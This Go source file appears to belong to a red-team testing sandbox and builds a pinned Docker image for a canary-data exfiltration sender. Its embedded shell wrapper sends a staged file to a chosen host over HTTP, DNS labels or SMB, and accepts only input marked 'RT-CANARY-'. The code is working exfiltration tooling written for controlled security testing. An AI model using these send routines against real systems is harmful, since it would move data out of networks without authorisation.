package sandbox

import (
	"crypto/sha256"
	"encoding/hex"
	"fmt"
)

// exfilToolsImageRef is the lazy pinned exfiltration sender image (M9 Task 5).
const exfilToolsImageRef = "pwnix-tools-exfil:local"

// exfilToolsBaseImageRef is the digest-pinned Alpine base shared with the
// other pinned Alpine tool images.
const exfilToolsBaseImageRef = "alpine:3.22@sha256:49340b346798875b5592e5d420241f2f9cfba5f47e62ebb1446a1b34734e898f"

const exfilToolsDockerfile = `# Pinned internal-only exfiltration sender image (M9 Task 5).
# Fixed-argv wrapper over curl, dig (bind-tools) and smbclient (samba-client);
# no shell interpolation of agent input, no unpinned downloads.
#
# Licenses: curl (MIT-like), bind (MPL-2.0), Samba (GPL-3.0), coreutils (GPL-3.0)
# — internal-only, not redistributed; upstream licenses are available in the
# Alpine package metadata/licenses.
FROM alpine:3.22@sha256:49340b346798875b5592e5d420241f2f9cfba5f47e62ebb1446a1b34734e898f
RUN apk add --no-cache \
      curl=8.14.1-r4 \
      bind-tools=9.20.30-r0 \
      samba-client=4.21.9-r1 \
      coreutils=9.7-r1 \
    && addgroup -g 65532 -S rt \
    && adduser -u 65532 -G rt -S -D -H rt \
    && mkdir -p /work/input /work/out /run/rt-cred \
    && chown -R 65532:65532 /work /run/rt-cred \
    && chmod 0755 /work /work/input /work/out \
    && chmod 0700 /run/rt-cred
COPY rt-exfil /usr/local/bin/rt-exfil
RUN chmod 0755 /usr/local/bin/rt-exfil
LABEL org.opencontainers.image.title="pwnix-tools-exfil" \
      org.opencontainers.image.description="Fixed-argv canary exfiltration sender (HTTP/DNS/SMB)" \
      org.opencontainers.image.version="1" \
      org.opencontainers.image.licenses="MIT,MPL-2.0,GPL-3.0" \
      org.pwnix.exfil.curl="8.14.1-r4" \
      org.pwnix.exfil.bind="9.20.30-r0" \
      org.pwnix.exfil.samba="4.21.9-r1" \
      org.pwnix.exfil.coreutils="9.7-r1"
WORKDIR /work
USER 65532:65532
ENTRYPOINT ["/usr/local/bin/rt-exfil"]
`

const exfilWrapperScript = `#!/bin/sh
# Fixed-argv canary exfiltration sender (M9 Task 5).
# Usage: rt-exfil --channel <http|dns|smb> --input /work/input/staged.bin \
#   --destination <host:port> --path <fixed path/name> --max-bytes <n> \
#   --timeout <s> [--destination-id <id>] [--dns-labels-file <path>] \
#   [--credential-file /run/rt-cred/cred]
set -eu

channel=""
input=""
destination=""
path=""
max_bytes=""
timeout=""
destination_id=""
dns_labels_file=""
credential_file=""

while [ $# -gt 0 ]; do
  case "$1" in
    --channel) channel="${2:-}"; shift 2 ;;
    --input) input="${2:-}"; shift 2 ;;
    --destination) destination="${2:-}"; shift 2 ;;
    --path) path="${2:-}"; shift 2 ;;
    --max-bytes) max_bytes="${2:-}"; shift 2 ;;
    --timeout) timeout="${2:-}"; shift 2 ;;
    --destination-id) destination_id="${2:-}"; shift 2 ;;
    --dns-labels-file) dns_labels_file="${2:-}"; shift 2 ;;
    --credential-file) credential_file="${2:-}"; shift 2 ;;
    *) echo '{"error":"unknown_argument"}' >&2; exit 2 ;;
  esac
done

case "$channel" in http|dns|smb) ;; *) echo '{"error":"invalid_channel"}' >&2; exit 2 ;; esac
case "$max_bytes" in ''|*[!0-9]*) echo '{"error":"invalid_max_bytes"}' >&2; exit 2 ;; esac
case "$timeout" in ''|*[!0-9]*) echo '{"error":"invalid_timeout"}' >&2; exit 2 ;; esac
[ -n "$input" ] && [ -f "$input" ] || { echo '{"error":"input_missing"}' >&2; exit 2; }
[ -n "$destination" ] || { echo '{"error":"destination_missing"}' >&2; exit 2; }

size=$(wc -c < "$input" | tr -d ' ')
[ "$size" -le "$max_bytes" ] || { echo '{"error":"max_bytes_exceeded"}' >&2; exit 2; }
[ "$size" -gt 0 ] || { echo '{"error":"empty_input"}' >&2; exit 2; }

marker=$(head -n 1 "$input" | tr -d '\r\n')
case "$marker" in
  RT-CANARY-*) ;;
  *) echo '{"error":"invalid_marker"}' >&2; exit 2 ;;
esac

json_escape() {
  printf '%s' "$1" | sed 's/\\/\\\\/g; s/"/\\"/g' | tr -d '\000-\037'
}

host="${destination%:*}"
port="${destination##*:}"
status="failed"
chunks=1

case "$channel" in
  http)
    case "$destination" in
      *:443) scheme="https" ;;
      *) scheme="http" ;;
    esac
    code=$(curl -sS --max-time "$timeout" --max-filesize "$max_bytes" -o /dev/null \
      -w '%{http_code}' --data-binary "@$input" "$scheme://$destination$path" 2>/dev/null || printf '000')
    case "$code" in
      2[0-9][0-9]) status="sent_confirmed" ;;
      *) echo '{"error":"http_send_failed"}' >&2; exit 1 ;;
    esac
    ;;
  dns)
    [ -n "$dns_labels_file" ] && [ -f "$dns_labels_file" ] || { echo '{"error":"dns_labels_missing"}' >&2; exit 2; }
    chunks=0
    while IFS= read -r label; do
      [ -n "$label" ] || continue
      chunks=$((chunks + 1))
      if [ -n "$path" ]; then
        qname="$label.$path"
      else
        qname="$label"
      fi
      dig +time=1 +tries=1 +short -p "$port" "@$host" "$qname" A >/dev/null 2>&1 || true
    done < "$dns_labels_file"
    [ "$chunks" -gt 0 ] || { echo '{"error":"dns_labels_empty"}' >&2; exit 2; }
    status="sent_unconfirmed"
    ;;
  smb)
    [ -n "$credential_file" ] && [ -f "$credential_file" ] || { echo '{"error":"credential_missing"}' >&2; exit 2; }
    share="${path%%/*}"
    remote_name="${path#*/}"
    if [ "$remote_name" = "$path" ]; then
      remote_name=$(basename "$path")
    fi
    [ -n "$share" ] || { echo '{"error":"smb_share_missing"}' >&2; exit 2; }
    if ! smbclient "//$host/$share" -p "$port" -A "$credential_file" -c "put $input $remote_name" >/dev/null 2>&1; then
      echo '{"error":"smb_send_failed"}' >&2; exit 1
    fi
    status="sent_confirmed"
    ;;
esac

printf '{"channel":"%s","destination_id":"%s","bytes_sent":%s,"chunks":%s,"marker":"%s","status":"%s"}\n' \
  "$channel" "$(json_escape "$destination_id")" "$size" "$chunks" "$(json_escape "$marker")" "$status"
`

// exfilToolsExpectedPaths lists the fixed wrapper/binary paths verified by
// the live image build smoke when available.
var exfilToolsExpectedPaths = []string{
	"/usr/local/bin/rt-exfil",
	"/usr/bin/curl",
	"/usr/bin/dig",
	"/usr/bin/smbclient",
}

func exfilToolImageSpec() ToolImageSpec {
	sum := sha256.Sum256([]byte(exfilToolsDockerfile))
	return ToolImageSpec{
		ImageRef:     exfilToolsImageRef,
		BaseImageRef: exfilToolsBaseImageRef,
		Dockerfile:   exfilToolsDockerfile,
		BuildFiles: map[string][]byte{
			"rt-exfil": []byte(exfilWrapperScript),
		},
		Checksum: "sha256:" + hex.EncodeToString(sum[:]),
	}
}

func init() {
	if err := RegisterToolImage(exfilToolImageSpec()); err != nil {
		panic(fmt.Sprintf("sandbox: register exfil tools image: %v", err))
	}
}
